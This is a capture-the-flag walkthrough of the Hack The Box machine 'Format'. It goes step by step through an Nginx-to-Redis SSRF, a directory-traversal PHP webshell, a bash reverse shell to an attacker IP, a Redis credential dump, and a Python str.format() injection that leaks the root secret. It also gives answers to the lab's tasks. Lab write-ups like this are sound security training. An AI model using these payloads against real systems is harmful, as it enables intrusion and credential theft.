# Format

[Machine link](https://app.hackthebox.com/machines/Format)

![Machine Badge](https://img.shields.io/badge/Machine-Format-yellow)
![OS](https://img.shields.io/badge/OS-Linux-orange)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-yellow)

| Property         | Value                                                                                                                           |
| ---------------- | ------------------------------------------------------------------------------------------------------------------------------- |
| **OS**           | Linux                                                                                                                           |
| **Difficulty**   | Easy                                                                                                                            |
| **Release Date** | 2023-05-12                                                                                                                      |
| **Retire Date**  | 2023-09-30                                                                                                                      |
| **IP**           | `10.129.229.3`                                                                                                                  |
| **Techniques**   | Gitea source review, Nginx→Redis Unix socket SSRF, PHP directory traversal RCE, Redis credential dump, Python `str.format()` injection (`sudo /usr/bin/license`) |
| **Tags**         | `#web` `#redis` `#lfi` `#rce` `#privesc` `#linux`                                                                               |

---

## Summary

**Format** is a Linux machine that highlights security issues caused by how an application is wired together. The foothold involves reviewing PHP source code on Gitea, uncovering a local file read/write (directory traversal) vulnerability, and abusing an Nginx reverse-proxy misconfiguration to send commands directly to a Redis Unix socket and upgrade an account to `pro`—unlocking file uploads and RCE as `www-data`. Lateral movement queries the Redis database to recover `cooper`'s SSH password, and privilege escalation exploits a Python `str.format()` injection vulnerability in `/usr/bin/license` (runnable via `sudo`) to leak the root secret.

---

## Enumeration

### Nmap Scan

```console
nmap -sC -A 10.129.229.3
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-21 14:35 +0100
Nmap scan report for 10.129.229.3
Host is up (0.43s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 c3:97:ce:83:7d:25:5d:5d:ed:b5:45:cd:f2:0b:05:4f (RSA)
|   256 b3:aa:30:35:2b:99:7d:20:fe:b6:75:88:40:a5:17:c1 (ECDSA)
|_  256 fa:b3:7d:6e:1a:bc:d1:4b:68:ed:d6:e8:97:67:27:d7 (ED25519)
80/tcp   open  http    nginx 1.18.0
|_http-server-header: nginx/1.18.0
|_http-title: Site doesn't have a title (text/html).
3000/tcp open  http    nginx 1.18.0
|_http-title: Did not follow redirect to http://microblog.htb:3000/
|_http-server-header: nginx/1.18.0
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 8888/tcp)
HOP RTT       ADDRESS
1   152.00 ms 10.10.14.1
2   152.16 ms 10.129.229.3

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 44.53 seconds
```

On entering the IP into my browser, it redirects to `http://app.microblog.htb`:

```console
❯ echo "10.129.229.3 app.microblog.htb" | sudo tee -a /etc/hosts
10.129.229.3 app.microblog.htb
❯ echo "10.129.229.3 microblog.htb" | sudo tee -a /etc/hosts
10.129.229.3 microblog.htb
```

### Task 1

**How many open TCP ports are listening on Format?**

**ans:** `3`

### Task 2

**The website on port 80 is a micro-blogging website. Users are allowed to create subdomains of what domain?**

**ans:** `microblog.htb`

### Task 3

**What application is hosted on TCP 3000?**

**ans:** `gitea`

### Task 4

**What is the name of the file that each microblog gets that contains a list of all of the files holding the content of the microblog?**

**ans:** `order.txt`

### Task 5

**What is the relative path of the page in a microblog that contains a directory traversal?**

In the `POST /edit/index.php` request, replacing the value of `id` with `/etc/passwd` prints out the contents of `passwd`.

**ans:** `/edit/index.php`

### Task 6

**What kind of database is queried by the site to see if the user is pro or not?**

Studying `microblog/microblog-template/index.php` on Gitea reveals the database type.

**ans:** `redis`

### Task 7

**Once your account is pro, what is the third option available alongside h1 and txt?**

Create a post on your microblog, intercept the request in Burp Suite, and send it to Repeater. To make our account `pro`, we exploit the Nginx→Redis proxy by sending:

```http
HSET /static/unix:%2Fvar%2Frun%2Fredis%2Fredis%2Esock:admin%20pro%20%22true%22%20aa/styles.css HTTP/1.1
Host: microblog.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0
Accept: text/css,*/*;q=0.1
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Referer: http://app.microblog.htb/


```

In addition to `h2` and `txt`, we now have `img`.

**ans:** `img`

### Task 8

**What is the relative path to the writable folder only available to pro users?**

When I upload an image and view it, the URL path contains `uploads`.

**ans:** `/uploads`

### Task 9

**What user is the webserver running as?**

Now we exploit the directory traversal to obtain a reverse shell.

First, we create our own post:

```console
id=../uploads/admin.php&txt=<?php+echo+"admin";+?>
```

When we visit `http://admin.microblog.htb/uploads/admin.php`, it prints `admin`.

Now we write a PHP webshell:

```console
id=../uploads/admin.php&txt=<?php+system($_REQUEST['cmd']);+?>
```

This time we append `?cmd=[whatever]` to the URL `http://admin.microblog.htb/uploads/admin.php?cmd=id` it returns `uid=33(www-data) gid=33(www-data) groups=33(www-data)`

Then we set up a listener

```bash
nc -lvnp 4444
listening on [any] 4444 ...
```

and visit the URL `http://admin.microblog.htb/uploads/admin.php?cmd=bash -c 'bash -i >%26 /dev/tcp/10.10.14.177/4444 0>%261'`

With that we receive a connection on our listener:

```console
connect to [10.10.14.177] from (UNKNOWN) [10.129.229.3] 53138
bash: cannot set terminal process group (600): Inappropriate ioctl for device
bash: no job control in this shell
www-data@format:~/microblog/admin/uploads$ ls
ls
6b294eabd957a4.52536702_ekqmjfgilhpon.png
admin.php
www-data@format:~/microblog/admin/uploads$ ls /home
ls /home
cooper
git
www-data@format:~/microblog/admin/uploads$ cd /home/cooper
cd /home/cooper
www-data@format:/home/cooper$ ls
ls
user.txt
www-data@format:/home/cooper$ cat user.txt
cat user.txt
cat: user.txt: Permission denied
```

**ans:** `www-data`

### Task 10

**What is the cooper user's password?**

`www-data` can list `/home/cooper` but lacks read permissions on `user.txt`, so we check the Redis database for passwords:

```console
redis-cli -s /var/run/redis/redis.sock
keys *
admin:sites
admin
cooper.dooper
cooper.dooper:sites
PHPREDIS_SESSION:k4mmte1ifqll5d6fcrvj9sa9sf
HGETALL admin
username
admin
password
admin
first-name
abc
last-name
def
pro
true
aa.microbucket.htb/styles.css
HTTP/1.0
HGETALL cooper.dooper
username
cooper.dooper
password
zooperdoopercooper
first-name
Cooper
last-name
Dooper
pro
false
```

**ans:** `zooperdoopercooper`

### Task 11: User Flag

**Submit the flag located in the cooper user's home directory.**

Now that we have `cooper`'s credentials, we SSH into the server:

```console
ssh cooper@10.129.229.3
cooper@format:~$ ls
user.txt
cooper@format:~$ cat user.txt
84eb…25b2
```

### Task 12

**What is the full path to the binary that cooper can run with root privileges using sudo?**

```console
cooper@format:~$ sudo -l
[sudo] password for cooper:
Matching Defaults entries for cooper on format:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User cooper may run the following commands on format:
    (root) /usr/bin/license
```

**ans:** `/usr/bin/license`

### Task 13

**What is the hidden secret used by the application?**

```console
cooper@format:~$ /usr/bin/license

Microblog license key manager can only be run as root

cooper@format:~$ sudo /usr/bin/license
usage: license [-h] (-p username | -d username | -c license_key)
license: error: one of the arguments -p/--provision -d/--deprovision -c/--check is required
cooper@format:~$ less /usr/bin/license
cooper@format:~$ cat /root/license/keys
cat: /root/license/keys: Permission denied
cooper@format:~$ cat /root/license/secret
cat: /root/license/secret: Permission denied
cooper@format:~$ cat /usr/bin/license
#!/usr/bin/python3

import base64
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.fernet import Fernet
import random
import string
from datetime import date
import redis
import argparse
import os
import sys

class License():
    def __init__(self):
        chars = string.ascii_letters + string.digits + string.punctuation
        self.license = ''.join(random.choice(chars) for i in range(40))
        self.created = date.today()

if os.geteuid() != 0:
    print("")
    print("Microblog license key manager can only be run as root")
    print("")
    sys.exit()

parser = argparse.ArgumentParser(description='Microblog license key manager')
group = parser.add_mutually_exclusive_group(required=True)
group.add_argument('-p', '--provision', help='Provision license key for specified user', metavar='username')
group.add_argument('-d', '--deprovision', help='Deprovision license key for specified user', metavar='username')
group.add_argument('-c', '--check', help='Check if specified license key is valid', metavar='license_key')
args = parser.parse_args()

r = redis.Redis(unix_socket_path='/var/run/redis/redis.sock')

secret = [line.strip() for line in open("/root/license/secret")][0]
secret_encoded = secret.encode()
salt = b'microblogsalt123'
kdf = PBKDF2HMAC(algorithm=hashes.SHA256(),length=32,salt=salt,iterations=100000,backend=default_backend())
encryption_key = base64.urlsafe_b64encode(kdf.derive(secret_encoded))

f = Fernet(encryption_key)
l = License()

#provision
if(args.provision):
    user_profile = r.hgetall(args.provision)
    if not user_profile:
        print("")
        print("User does not exist. Please provide valid username.")
        print("")
        sys.exit()
    existing_keys = open("/root/license/keys", "r")
    all_keys = existing_keys.readlines()
    for user_key in all_keys:
        if(user_key.split(":")[0] == args.provision):
            print("")
            print("License key has already been provisioned for this user")
            print("")
            sys.exit()
    prefix = "microblog"
    username = r.hget(args.provision, "username").decode()
    firstlast = r.hget(args.provision, "first-name").decode() + r.hget(args.provision, "last-name").decode()
    license_key = (prefix + username + "{license.license}" + firstlast).format(license=l)
    print("")
    print("Plaintext license key:")
    print("------------------------------------------------------")
    print(license_key)
    print("")
    license_key_encoded = license_key.encode()
    license_key_encrypted = f.encrypt(license_key_encoded)
    print("Encrypted license key (distribute to customer):")
    print("------------------------------------------------------")
    print(license_key_encrypted.decode())
    print("")
    with open("/root/license/keys", "a") as license_keys_file:
        license_keys_file.write(args.provision + ":" + license_key_encrypted.decode() + "\n")

#deprovision
if(args.deprovision):
    print("")
    print("License key deprovisioning coming soon")
    print("")
    sys.exit()

#check
if(args.check):
    print("")
    try:
        license_key_decrypted = f.decrypt(args.check.encode())
        print("License key valid! Decrypted value:")
        print("------------------------------------------------------")
        print(license_key_decrypted.decode())
    except:
        print("License key invalid")
    print("")
cooper@format:~$ redis-cli -s /var/run/redis/redis.sock
redis /var/run/redis/redis.sock> hset rooted username rooted
(integer) 1
redis /var/run/redis/redis.sock> hset rooted first-name "password:"
(integer) 1
redis /var/run/redis/redis.sock> hset rooted last-name "{license.__init__.__globals__[secret]}"
(integer) 1
redis /var/run/redis/redis.sock> sudo license -p rooted
(error) ERR unknown command `sudo`, with args beginning with: `license`, `-p`, `rooted`,
redis /var/run/redis/redis.sock> sudo /usr/bin/license -p rooted
(error) ERR unknown command `sudo`, with args beginning with: `/usr/bin/license`, `-p`, `rooted`,
redis /var/run/redis/redis.sock> exit
cooper@format:~$ sudo license -p rooted

Plaintext license key:
------------------------------------------------------
microblogrooted?1h<pFY!#.bE2mFruVt.uuGh6s\_1:ej2d(YNpG9password:unCR4ckaBL3Pa$$w0rd

Encrypted license key (distribute to customer):
------------------------------------------------------
gAAAAABrKVIwDYo_5yh1XwRdSy9ClMRSVIyuTkFe-xm9zD4rnHIP_DuyxKImHnEF-52VdhGaXr04rVMAKSi0Kp1tlwcBG5QSNBH_Wnj9wgByhBUW7LZAwOXiQMUWzusU60ZtgLMkNtCn6Hkw92zDTmGxAUpUWCRkKIT6mQ0UwJC69RLw4gF-K-T5BFPaICc_ZNP4vix2rf4S
```

**ans:** `unCR4ckaBL3Pa$$w0rd`

### Root Flag

We `su` to `root` using the leaked secret, which also serves as the root password:

```console
cooper@format:~$ su -
Password:
root@format:~# ls
license  reset	root.txt
root@format:~# cat root.txt
582b…d8f2
```
